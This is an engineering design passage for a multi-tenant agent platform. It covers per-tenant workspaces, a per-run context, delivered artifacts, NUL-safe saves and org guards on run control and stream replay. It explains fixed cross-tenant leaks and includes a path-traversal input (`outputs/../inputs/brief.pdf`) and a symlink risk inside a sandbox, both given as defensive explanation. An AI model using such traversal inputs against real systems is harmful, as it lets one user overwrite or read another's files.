   409). `executor._claim_run_org` is the one writer of `_RUN_ORG`. A live
   entry of another org raises `RunTenantConflict` and is never overwritten.
   A run pops only the entry that it set itself. On the stream path the
   relay mark and the RUN_STARTED event lie inside the main try. So a client
   that closes the stream at the first event still reaches the pop. A
   conflict also clears the run identity and the run correlation.
9. Step 2 of `_get_workspace_path` gives the caller's tenant dir for a
   shared agent (`_tenant_agent_workspace`), and `_member_agent_workspace`
   for a personal one. A team agent keeps the older rule.
10. `_allowed_workspace` has no `repos/` read arm. A stored path is allowed
   under the caller's own personal dir or the caller's own tenant dir.
11. The session upload, PUT, DELETE and promote work in the tenant dir.
    `_refuse_shared_clone_write` stays as a backstop.
12. The fault-in never writes into a clone. For a tenant dir it restores
    only for a caller of that tenant, and it reads the older `''` row of
    that tenant when `o:<org>` has none. A DELETE removes both rows.

**Old data (R6).** The files in `repos/<agent>/outputs|inputs|agent-data`
belong to mixed tenants, and nothing records whose they are. So nothing
moves them into a tenant, and no route serves them now. They stay on disk
until the owner decides. The blob rows carry their tenant (S15), so the
tenant dir restores them per tenant.

**What happens to an old Projects chat document.** The ArtifactCard link
is `/api/agent/workspace/<sid>/file?path=outputs/<name>`. The old session
stores the clone as its workspace, and that path now counts as absent. So
step 2 gives the caller's tenant dir. The file is not on disk there, so the
fault-in reads the blob row. The rules that follow come from that path.

- A document written after S15 (2026-09-29) has a row with `instance=''`
  and the tenant of its run. It opens, and Download works, for a member of
  that tenant. The first open copies it into the tenant dir.
- A member of another tenant gets 404, and the clone copy is never served.
- A document written before S15 has no row, because RLS refused the write.
  Its link now answers 404. Before this part, any org could read it.

`test_an_old_document_opens_for_its_own_tenant_only` proves the first two.

✅ **H-227 narrows the first rule to the thread (2026-10-04, §22.9).** A
document of the Projects chat now goes to its thread's own folder,
`outputs/<thread slug>/`, and only a session of that thread lists or opens
it. A document from before H-227 lies in the flat `outputs/`. Its old link
opens only for the session that the blob history shows wrote those bytes.
The row can be the tenant row or the older `''` row. Any other member of
the tenant gets 404, and the fault-in writes nothing for them.

**The email follow-ups of the part 2 review.**

1. (P1) `load_artifact_attachments` fails closed. One refused ref fails the
   send and the draft with 422, and nothing goes out. The email assistant's
   `send_email` docstring, `_attachment_refs` and `instructions.md` stop
   telling the model to attach with `"<agent>:<path>"`.
2. (P2) `actions._load_action_attachments` uses the same three calls as the
   send path: `_member_agent_workspace`, `_safe_resolve` and
   `_is_blocked_path`. A rule runs with no request, so a refused ref is
   skipped with a warning.
3. (P2) The GET fault-in never writes into a shared clone. No session root
   is a clone now, and `_faultin_from_store` refuses a clone root too.

**Acceptance.** `tests/unit/test_h201_tenant_workdirs.py` runs the R8
tests on the phase 4 catalog, as the NOBYPASSRLS app role.

- Org A's and org B's runs of one shared agent write to two dirs and two
  blob rows. The clone does not change.
- Each org's session reads only its own files. Org B cannot see org A's
  output through the tree, the file, the history or the artifact list. A
  stored path of org A's dir, or of the clone, reads as absent.
- The upload to a shared agent's session works again, and it lands in the
  caller's tenant dir.
- A run with no tenant writes nothing, on the batch and the stream path.
- The rehydrate restores only the run's tenant.
- A personal agent is unchanged.
- The Projects chat flow works: `write_artifact`, then the link, then
  `GET .../file`, and the fault-in after the disk copy is gone.

**Mutations.** Each one below fails at least one test.

| Mutation | Tests that fail |
|---|---|
| a run with no tenant falls back to the clone | 6 |
| the tenant dir keyed by nothing, one folder for every org | 9 |
| the store key of a tenant dir back to `''` | 6 |
| the refusal caught by the self-anneal | 1 |
| the batch run's store key back to the manifest key | 1 |
| the stream rehydrate back into the clone | 1 |
| the git helpers given the tenant dir | 2 |
| the rehydrate drops the older rows | 1 |
| the older rows win over the tenant key | 1 |
| the `repos/` read arm put back | 4 |
| the tenant arm of `_allowed_workspace` takes any tenant | 1 |
| step 2 derives the clone for a shared agent | 6 |
| the fault-in drops its older-row fallback | 2 |
| the fault-in drops its clone guard | 1 |
| the fault-in drops its tenant check | 1 |
| the GET fault-in drops the caller's tenant | 2 |
| the upload write-through drops the caller's tenant | 1 |
| a delete leaves the older row | 1 |
| the Projects dispatch drops the tenant | 1 |
| `/agent/run` and `/agent/run/async` drop the caller's tenant | 2 |
| the live-run guard removed from both batch routes | 2 |
| `_claim_run_org` overwrites a live entry of another org | 2 |
| a batch run pops an entry that it did not set | 1 |
| a stream run pops an entry that it did not set | 1 |
| the RUN_STARTED event back before the stream's main try | 1 |
| a refused attach ref skipped, as before | 5 |
| the rule action's source back to `_agent_workspace_dir` | 1 |
| `_is_blocked_path` removed from the rule action | 1 |
| `_safe_resolve` back to `startswith` in the rule action | 1 |

**What this part does not do.** H-201 in `HANDOFF.md` lists each item.

- **The concurrent-run race, above. This is the next slice.** Make
  `_WRITE_ARTIFACT_CONTEXT` a per-run ContextVar for `workspace_root`,
  `instance` and `session_id`. Move every reader to it, and that includes
  `resolve_relay_thread_id`.
- A personal agent that runs as a sub-agent gets no instance. The sub-task
  payload has no `user_email`, so the run works in `o:<org>` and not in the
  member's own dir (the review's P2-c).
- `_bind_run_instance` does not stamp `o:<org>`. The logs and the presence
  key of a shared run show no partition.
- The `t:<team>` key has no tenant, and the `u:<email>` key has none.
- An agent with a `workspace_root` in `config.json` still works in that one
  folder for every tenant. No agent in `apps/agents/` declares one.
- A session-override run (the App Workshop) writes blob rows with
  `instance=''`. Two tenants can collide on the primary key there.
- `notes/dispatch.py` writes its document draft into the clone of the
  document agent, and to the blob store with `instance=''`.
- Three background callers pass no tenant, so a shared agent there is
  refused. Each is best-effort. They are the webhook route and a CRON workflow
  run. A manual run has the request's tenant. The third is the email
  specialist consult (`drafting.py:1526`) that the email scheduler starts. Both
  Workflows and Email are `preview`.
- The Copilot sub-agent path mirrors its files under the parent's agent
  name and key. The link opens through the fault-in, but the rows are keyed
  to the parent.

**Verification.**

```bash
eval "$(bash scripts/dev_db.sh --export)"
uv run pytest tests/unit/test_h201_tenant_workdirs.py \
  tests/unit/test_h201_artifact_routes.py \
  tests/unit/test_h201_email_artifact_sources.py \
  tests/unit/test_h201_readers_under_rls.py \
  tests/unit/test_chat_write_under_rls.py -q -rs
DATABASE_URL=postgresql+psycopg://acb:acb@127.0.0.1:5434/acb_tenant \
  uv run pytest tests/unit/test_blob_store_instance.py \
  tests/unit/test_blob_store_durability.py -q -rs
```

The `-rs` output must show no skip.

### 21.16 H-201 part 4 — the run's artifact context is per run

**Status: BUILT 2026-09-30.** This part closes the concurrent-run race that
§21.15 recorded. It also closes P2-c of the part 3 review, and it stamps the
`o:<org>` key of a shared run.

**The defect.** `_WRITE_ARTIFACT_CONTEXT` was one dict for the whole gateway
process. It held the workspace, the tenant key and the session of the run.
The gateway is one uvicorn process. So when a run of org A and a run of
org B overlapped, the later setup overwrote the earlier. Run A's
`write_artifact` then wrote A's document into B's tenant dir, and it posted
the event to B's session.

**The fix.** The context is a ContextVar that holds an immutable mapping.
`acb_skills.write_artifact.artifact_context()` is the one reader. The name
`_WRITE_ARTIFACT_CONTEXT` is gone from the tree, and a test keeps it gone.

| Function | What it does |
|---|---|
| `artifact_context()` | Reads the run's mapping. It is empty when no run is bound. |
| `bind_artifact_context(**v)` | Sets a new mapping at the run boundary. |
| `derive_artifact_context(**c)` | Sets a changed copy. `None` removes a key. |
| `artifact_context_scope()` | Restores the value from before the block. |
| `enter_artifact_context()` / `reset_artifact_context(t)` | The same scope for an async generator. |

**Every path, and how it carries the context.**

| Path | How |
|---|---|
| Stream run (`run_agent_stream`) | Binds after the workspace resolves. A token taken at the top resets it in the `finally`. |
| Batch run (`run_agent`) | Binds in `_run_agent_inner`, inside `artifact_context_scope()`. A nested run gives the parent its value back. |
| MAF tool call | Runs in the run's task, or in a copy that `gather` makes. No change was needed. |
| A task that a run spawns | `ensure_future` and `create_task` copy the context. The blob mirror and `_notify` read their own run. |
| Copilot SDK tool and permission callbacks | The SDK starts each call on its reader thread with no context. `copilot_agent.carry_run_context(agent)` wraps each prepared tool handler and the permission handler, so each call runs in a copy of the run's context. Every Copilot path calls it: the stream path, the batch path (`_run_with_maf_agent`), the Copilot sub-agent and `code_session`. |
| `asyncio.to_thread` | Copies the context into the worker thread. `run_script` builds the script's env there. |
| A bare `run_in_executor` | Copies nothing. A reader there sees an empty context and fails closed. No site reads the context that way. |
| Sub-agent (`_run_sub_agent_streaming`) | Derives its OWN copy: its workspace, its store key, its agent name, its run id and its integrations. The session, the gateway and the member stay the parent's. Its token restores the parent's exact value. |
| The sandbox root | `_maybe_sandbox_session_workspace` and `code_session` set `permission_check_root` in the run's own copy. |

**Fail closed.** A frame with no run context writes nothing and emits to no
session. `write_artifact` answers an error, where it used to write to a temp
dir. `save_note`, `recall_notes` and `get_errors` refuse, where they used
the gateway's cwd. The permission policy refuses a write to a path with no
workspace (`write_without_workspace`). `resolve_run_queue` and
`resolve_relay_thread_id` lost the "single live run" guess, which gave a
frame with no run the stream of whatever run was live.

**P2-c — a delegated personal agent.** A batch run that starts inside the
artifact context of another run is a delegation. That covers `call_agent`,
`delegate_to_agent` and the MAF sub-agent. Its member is the parent's bound
`member`, never the payload's `user_email`. The Copilot sub-agent uses the
same member. `executor._delegated_instance` keys a personal agent by that
member, so it works in `u:<email>`. A personal agent with no member raises
`RunWorkspaceRefused`. It never falls back to `o:<org>`.

**Also closed.** §21.15 recorded that the Copilot sub-agent path mirrored
its files under the parent's agent name and key. The sub-agent's own
context now carries its own agent name and store key, so its blob rows are
its own.

**The `o:` stamp.** `_bind_run_instance` now stamps the key that the run
works in, after `_resolve_run_workspace`. A shared run's logs and its
presence key show `o:<org>`.

**Behaviour that changes for a Copilot agent.** Its tools now see the
whole context of their run, and not only the artifact context. The acting
member, the tenant binding, the credential binding and the relay thread
reach them. A `call_agent` from a Copilot parent now streams its sub-agent
through the relay, where it fell to the batch path before.

**Acceptance.** `tests/unit/test_h201_run_context.py` holds 17 tests. The
R8 test runs on the phase 4 catalog, as the NOBYPASSRLS app role.

- Two overlapping runs of org A and org B on one event loop each write to
  their own tenant dir. Each blob mirror and each event reach their own run.
  This holds on the MAF path and on the real Copilot tool adapter, called
  from another thread as the SDK calls it.
- The same pair through `run_agent` writes its own dir, its own blob row
  and its own session on the R8 database.
- A worker thread of a run keeps that run's context. A bare executor thread
  sees none.
- A sub-agent gets its own context. A sibling task of the parent, and the
  parent after the sub-agent, still see the parent's own mapping.
- A delegated personal agent works in the parent member's `u:` dir, on the
  batch path and on the Copilot path. With no member it is refused.
- A shared run stamps `o:<org>`, on the batch path and on the stream path.
- The executor's own Copilot paths carry the context. A write_artifact call
  from another thread lands in the run's tenant dir and reaches the run's
  stream, through stream Tier 1.5 and through `_run_with_maf_agent`.
- `write_artifact.py` holds no module-level dict, under any name.
- With no context, nothing is written and no event reaches any stream.

**Mutations.** Each one below fails at least one test.

| Mutation | Tests that fail |
|---|---|
| the global dict put back | 8 |
| `carry_run_context` made a no-op | 2 |
| `asyncio.to_thread` in `run_script` swapped for a bare `run_in_executor` | 1 |
| the sub-agent's token reset removed | 1 |
| the sub-agent's derive removed | 2 |
| the delegated batch run takes its member from the payload | 1 |
| the Copilot sub-agent ignores the parent's member | 2 |
| a personal agent with no member is not refused | 2 |
| the batch run's `o:` stamp removed | 1 |
| the stream run's `o:` stamp removed | 1 |
| the "single live run" fallback put back in `resolve_run_queue` | 2 |
| the "single live run" fallback put back in `resolve_relay_thread_id` | 2 |
| the temp-dir fallback put back in `write_artifact` | 2 |
| the permission policy allows a write with no workspace | 2 |
| the stream run's token never reset | 1 |
| the carry loop removed from stream Tier 1.5 | 1 |
| the carry loop removed from `_run_with_maf_agent` | 1 |
| a module-level dict added to `write_artifact.py` | 1 |

**What this part does not do.** H-201 in `HANDOFF.md` lists each item.

- `/copilot/chat` and the gateway's `/pull` routes run the orchestrator
  agent with no artifact context. Its `delegate_to_agent` therefore starts
  a batch run that is not seen as a delegation, so a personal agent there
  resolves no member. That run then works in `o:<org>`, as before this part.
  The orchestrator agent has no `write_artifact`.
- The `_RUN_QUEUES` registry and `_RUN_ORG` are still plain dicts keyed by
  thread id. They are keyed per run, so this part leaves them.
- The items of §21.15 that this part does not name stay open.

**Verification.**

```bash
eval "$(bash scripts/dev_db.sh --export)"
uv run pytest tests/unit/test_h201_run_context.py \
  tests/unit/test_h201_tenant_workdirs.py -q -rs
```

The `-rs` output must show no skip.

### 21.17 A document of a delegated agent opens in the chat that asked

**Status: BUILT 2026-10-05.** A live bug, found in the gateway log.

**The defect.** A member asked the Projects chat for a project brief from
the Welmont School emails. projects-assistant called email-assistant with
`call_agent`. email-assistant is a personal agent, so its sub-run works in
the `u:<member>` dir of the member (§21.16, P2-c). Its `write_artifact`
wrote the brief into that dir. The card showed in the Projects chat, and its
link named the session of that chat. The session route serves that link
from the working dir and the thread folder of the chat. So Open, Download
and PDF answered 404.

**The fix.** The run boundary of a delegated run binds `deliver_to`. It
holds four values of the chat that asked: the working dir, the store key,
the agent and the session. `write_artifact.delegation_target` reads them
from the parent's bound context, and from nothing else (R5). The target of
a delegated parent passes on, so a grandchild delivers to the chat at the
top. A batch run is no target, so its sub-run keeps its own dir.

| Tool of the delegated run | What it does now |
|---|---|
| `write_artifact`, a path in `outputs/` or in no folder | Writes into the thread folder of the chat (H-227). The card, the link and the blob row name the chat. |
| `write_artifact`, a path that resolves anywhere else in the chat's dir | Refuses. A file in `inputs/` reads as an upload of the member, and `agent-data/` is the memory of the chat's agent. |
| `write_artifact`, a path in `agent-data/` | Writes into the dir of the sub-agent, as before. It shows no card and no link, because no chat can open that dir. |
| `share_artifact` | Copies a file of the sub-agent's own `outputs/` into the thread folder of the chat, and shows the copy. The same bytes again use the same copy. It refuses a file of its `agent-data/` and a dotfile, because in a room every member reads what the chat holds. |
| `save_note` | No change. A note is the memory of the sub-agent, and it shows no card. |

**Why the write uses the safe opener.** The sandbox container of a covered
chat mounts the thread folder at `/workspace/outputs`, read-write. The
container can put a link there. So the delivered write opens each part with
`acb_skills.safe_open`, and a link at any depth stops the write. The next
`run_command` of the chat sees the brief at `/workspace/outputs/reports/…`.

**The path rule (fix round 1).** The first version checked the head of the
input string, before the path resolved. So `outputs/../inputs/brief.pdf`
passed, resolved into the upload folder of the chat, and replaced the
member's upload with `overwrite=True`. Now the rule refuses a `..` or `.`
part, a NUL, a drive and a `:` before any resolve. Then the rule reads the
RESOLVED, thread-scoped path, and only `outputs/` passes.

**The lock and the quota (fix round 1).** A delegated write holds the
broker's dir lock of the chat's working dir (`SandboxBroker.host_dir_of`).
The chat's own file tools and every container on the dir take that lock too.
While a container on that dir is over its quota, the write refuses, as
`TenantFileStore.write` does. The reuse check compares the size before
it reads a file of the chat.

**Option (b), not taken.** The event could name the dir of the sub-agent,
and the route could serve from it. Then one link has two possible sources,
and a chat session then reaches the dir of one member. The tree, the history, the
fault-in and the container would each need the same rule. Option (a) keeps
one dir for each chat.

**Acceptance.** `tests/unit/test_delegated_artifact_card.py`. Its R8 half
runs on the phase 4 catalog as the NOBYPASSRLS app role.

- The real executor runs a covered projects-assistant chat that calls
  email-assistant (the MAF path). The brief lands in the thread folder of
  the chat, and the card names the chat. A Copilot sub-agent does the same.
- The link of the card answers 200, and its PDF form too, for the member
  who asked. It answers 404 for another member of the organization. With
  the disk copy gone, the fault-in restores it for that member only.
- With no `deliver_to`, the same write gives the 404 of the bug.
- A run that nobody delegated writes where it always did.

**Mutations.** Each one fails at least one test of the suite.

| Mutation | Tests that fail |
|---|---|
| `write_artifact` ignores `deliver_to` | 7 |
| `share_artifact` ignores `deliver_to` | 1 |
| `delegation_target` passes on no inherited target | 2 |
| the batch path binds no `deliver_to` | 1 |
| the Copilot sub-agent drops `deliver_to` | 2 |
| the blob row names the sub-agent, not the chat | 3 |
| the delivered write follows a link | 1 |
| a batch parent is a target too | 1 |
| both `..` refusals removed (fix round 1) | 1 |
| the head check on the resolved path removed | 3 |
| the first rule put back: the head of the input string, no `..` refusal | 6 |
| a delegated share takes any file of its dir | 1 |
| a delegated share takes a dotfile of its `outputs/` | 1 |
| the dir lock not taken | 1 |
| the quota ignored | 1 |
| the reuse check reads before it compares the size | 1 |

**Verification.**

```bash
eval "$(bash scripts/dev_db.sh --export)"
uv run pytest tests/unit/test_delegated_artifact_card.py \
  tests/unit/test_h227_thread_scope.py tests/unit/test_delegation_no_egress.py -q -rs
```

The `-rs` output must show no skip.

### 21.18 A NUL in a tool result fails no save (incident 2026-10-09)

**Status: BUILT 2026-10-09.** A live defect, GO-NARROWED. No migration and
no new table.

**What happened.** On 2026-10-09 a member of a beta organization ran
task-manager in a Tasks chat. The built-in `view` tool of the Copilot CLI
read an Excel file as text. Its result held the raw bytes of the ZIP
container, `PK\x03\x04\x14\x00`. Postgres refuses U+0000 in `text` and the
escape `\u0000` in `jsonb`. So `POST /chat/sessions/{id}/messages` answered
500 for 42 seconds, the fold failed too, and the reply was not saved.

**Rules.**

1. **One rule for a value that Postgres cannot store.**
   `acb_common.pg_text.storable` changes each NUL and each lone surrogate to
   U+FFFD. A writer calls it on the Python value, before `json.dumps` and
   before the bind. Do not write a second copy of the rule.
2. **The chat writers call it.** `_upsert_messages` calls it for the route,
   the fold and the mint. `_upsert_session`, `_patch_session`,
   `run_trace._persist_row` and `native_session_store._session_body` call it
   too. The ids of a message do not change, because the client finds its rows
   by them.
3. **U+FFFD, not a deletion.** The reader sees where the text changed. Each
   offset in the text stays correct, because the length does not change.
   Python's decoder and `sandbox/data_engine.py` use the same character.
4. **The model does not read a binary file as text.**
   `permission_policy._decide_read` reads the first 8 KB of a file in the
   workspace. A NUL or a known magic number refuses the read with the reason
   `read_binary_file`. The model reads the name, the kind and the size of the
   file. For a `.docx`, `.xlsx` or `.pdf` file, the text also names
   `read_attachment`.
5. **The binary refusal holds in `enforce` and in `audit`.** It is not a
   permission refusal. An approval only gives the model the same bytes again.
   The containment check runs first, so the check never opens a path outside
   the workspace.
6. **The check always approves an image name** (fix rounds 1 and 2). The
   `view` tool of the CLI asks the native `imageHelpersIsBinaryImageFile`.
   That function answers by the suffix alone, in any case, for `png`, `jpg`,
   `jpeg`, `gif`, `webp`, `bmp`, `ico`, `tif`, `tiff`, `heic` and `avif`.
   The tool then sends the file to the model as an image, and its text result
   holds no NUL. So the check keys on the same suffixes and does not open the
   file. A screenshot that a member attaches stays visible. The check still
   refuses PNG bytes under a name with no image suffix, because the CLI reads
   that file as text.
   ⚠️ **The list follows CLI 1.0.66.** Production fetches the CLI runtime of
   its SDK pin, 1.0.11 today (`scripts/vps_apply.sh`, the H-181 fetch). A CLI
   upgrade must check the list again against `imageHelpersIsBinaryImageFile`.
   `test_the_image_suffixes_are_exactly_the_cli_set` pins it.
7. **A file with a UTF-16 or UTF-32 byte order mark is text** (fix round 1).
   Its NULs are part of the text. Rule 1 guards the save of a NUL that comes
   through. UTF-16 text with no mark stays refused (fix round 2). Its sentence
   says that the file looks like UTF-16 text with no byte order mark, and it
   tells the agent to ask the member for a UTF-8 copy.
8. **A key collision keeps the first value** (fix round 1). Two dict keys can
   become one key after the change. `storable` keeps the value of the first
   key in the order of the dict and drops the later ones. It logs one
   `pg_text.key_collision` warning with the count, and never a key or a
   value.

**What this change does not do.**

- **`/v1/chat/completions`.** The log shows one failure of this route in the
  incident. Neither hop writes message text. The gateway logs usage numbers,
  and the Router writes `usage_event` and ledger rows of numbers and ids. So
  this change has nothing to repair there. The cause of that one failure is
  not known without its log line on the box.
- **The browser retry.** It has a limit. The 3-second rate came from the
  checkpoints of the stream route `app/api/agent/chat/route.ts`, one POST
  every 3 seconds while the stream runs. `gatewayFetch` retries a write only
  on `ECONNREFUSED`, and `postMessagesWithRetry` retries once. The member
  sees no error when a save fails, and that is a separate finding.
- **Other writers of model output.** `workflow_runs`, the email rule runner,
  the notes summaries and Mem0 do not call `storable`. They are not on the
  chat path, and Workflows is a preview app. Each one is a candidate for a
  later change.
- **The MAF file tools.** `TenantFileStore.read` decodes strict UTF-8, so a
  ZIP gives an error text and no bytes. A UTF-8 file that holds a NUL still
  reads, and rule 1 guards its save.

**Acceptance.**

1. A tool result that holds a NUL saves through the real route and the real
   fold, on the phase-4 catalog as the app role. The GET returns U+FFFD and
   no NUL.
2. An errored run with that result writes its `agent_run` row.
3. A read of a binary file in the workspace returns the sentence and not the
   bytes, in `enforce` and in `audit`.
4. A text file, a missing file and a path outside the workspace keep the
   decision that they had before.
5. The check approves a read of `screen.PNG`, `photo.webp` and a `.png` name
   that holds ZIP bytes. It approves a UTF-16 or UTF-32 file with a byte
   order mark.

**Verification.**

```bash
eval "$(bash scripts/dev_db.sh --export)"
uv run pytest tests/unit/test_chat_nul_persist.py -q -rs
```

The `-rs` output must show no skip. On the code before this change, 17 of
the 23 cases failed. The R8 fold case logged the exact error of the incident.
Fix round 1 added 14 cases. On the code of the first round, 12 of them failed,
and the other 2 are cases that must stay refused. The file now has 37 cases.

### 21.19 A live run of another org is not yours (task 4831)

**The defect.** `rooms._unsaved_thread` gives a thread with no
`chat_session` row to the caller. §21.11 refuses a SAVED thread of another
org. But a run can be live on a thread with no row anywhere, for example an
automation run.

The run keys of `stream_relay` (`cc:active`, `cc:runowner`, `cc:runactor`,
the stream) carried no tenant before task 4923. So a member of org B could
control such a run of org A, if the member knew its thread id. The member could stop it, steer
it, answer its question, edit over it, or start a run that superseded it.
The 409 of `_refuse_if_another_run_is_active` and of an edit also named the
member of org A.

**The rule.** "No row is yours" holds only in two cases. The thread has no
live run, or the run record of the live run names the caller's org.

1. `run_liveness.run_control_verdict(thread_id, organization_id)` reads the
   org of a live run from its run record (`cc:instance-runs:{owner}`).
   `start_detached` writes the `"org"` of that record from the session.
   Since task 4922, `cc:runowner` lives as long as `cc:active`. Since task
   5003, the holder decides first: a record that names an org answers
   before any other read. A record can still be missing, for example after
   a write that failed. Then the run is the caller's only when the holder
   is this process and its local run has the caller's org. Since task 4923
   the live-run index places no run, and with no holder the caller's own
   `cc:<org>:active` decides (item 10). The answer is `idle`, `own`,
   `foreign` or `unknown`. It adds no store.
2. `gateway/rooms.py` `refuse_run_of_another_org` is the ONE guard. It acts
   only for a room with `unknown_session` and no `resolve_failed`. A saved
   room keeps the room check of §21.11.
3. The guard answers 404 "Session not found" for `foreign`. That is the
   answer of a session of another tenant. It answers 503 for `unknown` (Redis did not
   answer) on a thread with no row, at every door. This fails closed, and
   it has a cost. During a Redis outage, a member's first message in a new
   chat gets 503. `/agent/run` on a new thread gets 503 too. Before this
   change, the stream door fell back to the direct stream. The member can
   send again when Redis is back.
4. Five doors call it after their room check and before they act:
   - the cancel route (`POST /agent/run/{thread_id}/cancel`),
   - the stream door (`POST /agent/run/stream`), before the mint and the
     turn route,
   - `_guard_run_thread` (`POST /agent/run`, `POST /agent/run/async`),
   - `POST /agent/respond-input`,
   - the edit route (`POST /chat/sessions/{id}/supersede`).
5. `stream_relay.cancel_run(thread_id, organization_id=...)` checks the org
   again, and does not touch a `foreign` run. The cancel route and
   `chat_supersede.settle_active_run` give it the session's org.
   `settle_active_run` asks the verdict first. A `foreign` run refuses the
   edit at once with a 409 that names nobody, and no cancel or wait runs.
   `cancel_run` does
   not refuse `unknown`. The guard refuses `unknown` first for a thread
   with no row. The database names the members of a saved room. So when
   Redis is down, a Stop there still cancels the local task. Since task
   5003, the org is a required keyword with no default, so each call runs
   the check. `None` runs the check, and a live run then reads `foreign`.
   Item 7 holds the full rule.
6. The org always comes from `UserContext.organization_id` (R5).
7. The Stop mark uses the same org (task 4348 slice 2a,
   `saas_multitenancy.md` MT-1e). `cancel_run` writes the mark as
   `cc:<org>:steer-stopped:<thread>`. One argument has two jobs. Each value
   runs the check of item 5, and `None` runs it too. The mark and the
   terminal give-back take the org only when it is a string. `None` writes
   no mark, and `steer` logs `steer.no_org`. A `foreign` run gets no mark, no cancel and no
   terminal event. Each gateway caller gives the session's org. The callers
   are the cancel route, the edit (`settle_active_run`) and a bare "stop"
   (`_apply_turn_decision`, ABORT). Fence:
   `tests/unit/test_run_control_tenant.py` (`test_cancel_run_union_*`).
8. The inner checks (task 4922, slice 2b-1 of task 4348,
   `saas_multitenancy.md` MT-1e). They hold even when the verdict reads
   `idle`, which is the state after the keys move under the org.
   - `start_detached` refuses a start with no org as its first statement
     (`RunOrgMissing`). The routes answer `run_org_missing`, never the
     direct stream.
   - `cancel_run` refuses a local task of another org. Each applier of the
     control bus carries its run's org, and a command of another org does
     not reach it.
   - Design G (decided, task 4348, answer 70025e60): a start of another
     org refuses while the run lives. The commits named "DESIGN G ONLY"
     hold this code. A revert of them must change this line too.
   - Fences: `tests/unit/test_run_org_guard.py`,
     `tests/unit/test_run_org_guard_design_g.py`.
9. The org keyword and the holder first (task 5003, slice 2b-2a of task
   4348, `saas_multitenancy.md` MT-1e). No key moves in this slice.
   - Each run-key function of `stream_relay` and `run_liveness` takes the
     org as a required keyword, and each production call names it. A call
     with no org logs `stream_relay.no_org`.
   - A Redis fault on the holder read of design G refuses the start
     (`RunHolderFault`). A failed holder write refuses the start too.
   - Fences: `tests/unit/test_run_org_guard.py`,
     `tests/unit/test_run_org_guard_design_g.py`,
     `tests/unit/test_run_control_tenant.py`.
10. The run keys under the org (task 4923, slice 2b-2b of task 4348,
    `saas_multitenancy.md` MT-1e). The stream, the flag, the actor, the
    source, the floor, the control channel and the recovery claim are
    `cc:<org>:<namespace>:<thread>`. A caller reads the keys of its own org
    only. The holder `cc:runowner` stays raw, and it is the guard across
    orgs (design G).
    - The verdict reads the holder first. With no holder, the caller's own
      flag decides. A holder of a dead process with no record reads as no
      holder (the stale-holder rule).
    - The read check reads the caller's own stream and no mark. A stream of
      another org, or of the raw shape before the release, reads as `idle`,
      and the reconnect reads nothing.
    - `settle_active_run` asks the verdict before it reads the flag.
    - Fences: `tests/unit/test_run_control_tenant.py`,
      `tests/unit/test_run_org_guard_design_g.py`,
      `tests/unit/test_tenant_keys_real_redis.py` (a private real Redis).

**Fence (R7).** The R8 fence is `tests/unit/test_run_control_tenant_r8.py`.
It runs the real room check as the app role. The hermetic fence is
`tests/unit/test_run_control_tenant.py`. Before the fix, the R8 case of the
cancel route failed. Org B stopped the live run of org A.

Before fix round 1, the R8 case of the edit route failed. With no `cc:runactor`, the
edit stopped the run of org A. With a `cc:runactor`, the 409 named the
member of org A.

**The read door (task 4838).**

The reconnect route is `GET /agent/run/{thread_id}/reconnect`. It
replayed the stream of a thread with no row to any caller. So a member of
org B with the thread id read the transcript of an org A run. That was true
during the run and for one hour after it. After the run, no run record and no
live-run entry is left. So `run_control_verdict` answers `idle`.

1. The drain task of `start_detached` marks the stream with its org. It
   writes the mark while the run streams, and again as it ends. The key is
   `cc:<org>:runstream:<thread>`, through the tenant-prefix wrapper. The
   org is the server-side org of the run. The value is the id (ms) of the
   head entry of the stream. The mark lives 60 seconds longer than the
   stream, and a parked stream lives 24 hours. The end write comes before
   `mark_inactive`.
2. A drain marks only the head that it marked first. It marks only while
   it still holds the thread (`stream_relay._StreamOrgMark`). A start puts
   a new token in `_RUN_TOKENS` before it cancels the last run. So a
   drain that outlives a reset never marks the stream of the next run. This
   is true also while the start waits for the last run to stop.
   The cost: a trim of `STREAM_MAXLEN` (50000 events) also moves the head.
   A run that long keeps its first mark. After it ends, its stream fails
   closed on a thread with no row.
3. Since task 4923 (item 10) the check reads the caller's own stream and
   no mark. The text of this item and of items 6 to 8 is the design of task
   4838, before the keys moved. `run_liveness.stream_read_check` asked
   `run_control_verdict` first. A
   live run decided as it does for a control. With no live run, the mark
   decided. The caller's org must have marked the stream. The mark must
   name the head entry that the stream holds now. So a mark never covers a
   newer run that reset the stream. No stream answers `idle`. The check
   also gives the head that its verdict covers. For a live run, it runs
   the verdict again after it reads the head. A run of another org that
   took the thread in between gives `foreign`. A run that ended in between
   leaves the mark to decide.
4. `gateway/rooms.py` `refuse_stream_of_another_org` is the read door's
   form of the ONE guard. It shares the room test and the answer of
   `refuse_run_of_another_org`: 404 "Session not found" for `foreign`, 503
   for `unknown`. The reconnect route calls it after its room check. The
   call comes before the response starts, so no event leaves.
5. The replay holds to the verdict of the check (`_StreamBinding` in
   `routes/agent.py`). For `idle` it reads no stream and sends only the end
   frame. A run that starts after the check is not covered by it. For
   `own`, the replay reads the stream head again after each read. When the
   head is another run's, it stops with the end frame and sends no event
   of that run. The check can give no head, for a live run with no entry
   yet. Then the replay takes the first head that it reads. It takes it
   only when the check gives `own` with that head again.
6. The replay accepts a moved head only when it moved to an entry that
   this reader has read. That is a trim behind the reader. The `since` of
   the request never counts. A reset inside the same millisecond as the
   last entry read is not seen. Task 4348 slice 2b closes it.
   The cost: a trim before the first read moves the head past the head
   that the check saw. On a live run of more than 50000 events, an own
   reconnect can then get the end frame early. This fails closed.
7. A stream with no mark of the caller's org fails closed (404), for a
   member of every org. The cost at the deploy: a stream of a run that
   ended before the deploy has no mark. A reconnect to such a stream on a
   thread with no row answers 404. This lasts up to one hour after the
   deploy, or 24 hours after a park. A thread with a row is not touched.
   The fold of a chat run writes the row, so most chats keep their replay.
8. `run_liveness.interrupt_run` marks the stream of a dead run. It uses
   the org of the run record, while the run is still marked active. A dead
   run with no record that names an org leaves an unmarked stream. Its
   reconnect on a thread with no row answers 404.

A thread whose row is in another org gets the room answer of §21.11 before
the guard runs. That answer is 403 "Not your conversation". The race of item
5 is real for a thread with no row at the check. An automation run, and a
run before its first fold, are such threads.

**Fence (R7), the read door.** The R8 cases are in
`tests/unit/test_run_control_tenant_r8.py`. Org B gets 404 and no event,
during the run and after it. Org A still replays. A thread with no stream
answers as before. A stream with no mark fails closed.

The R8 cases of item 5 are there too. A reconnect that passed on `idle`
reads no later run. An own reconnect stops when a run of another org
resets the stream, before it and during the live tail.

Before the fix, the R8 cases of org B failed in both windows. The three
cases of item 5 failed on the code of the first round. With the guard
made a no-op, six cases fail.

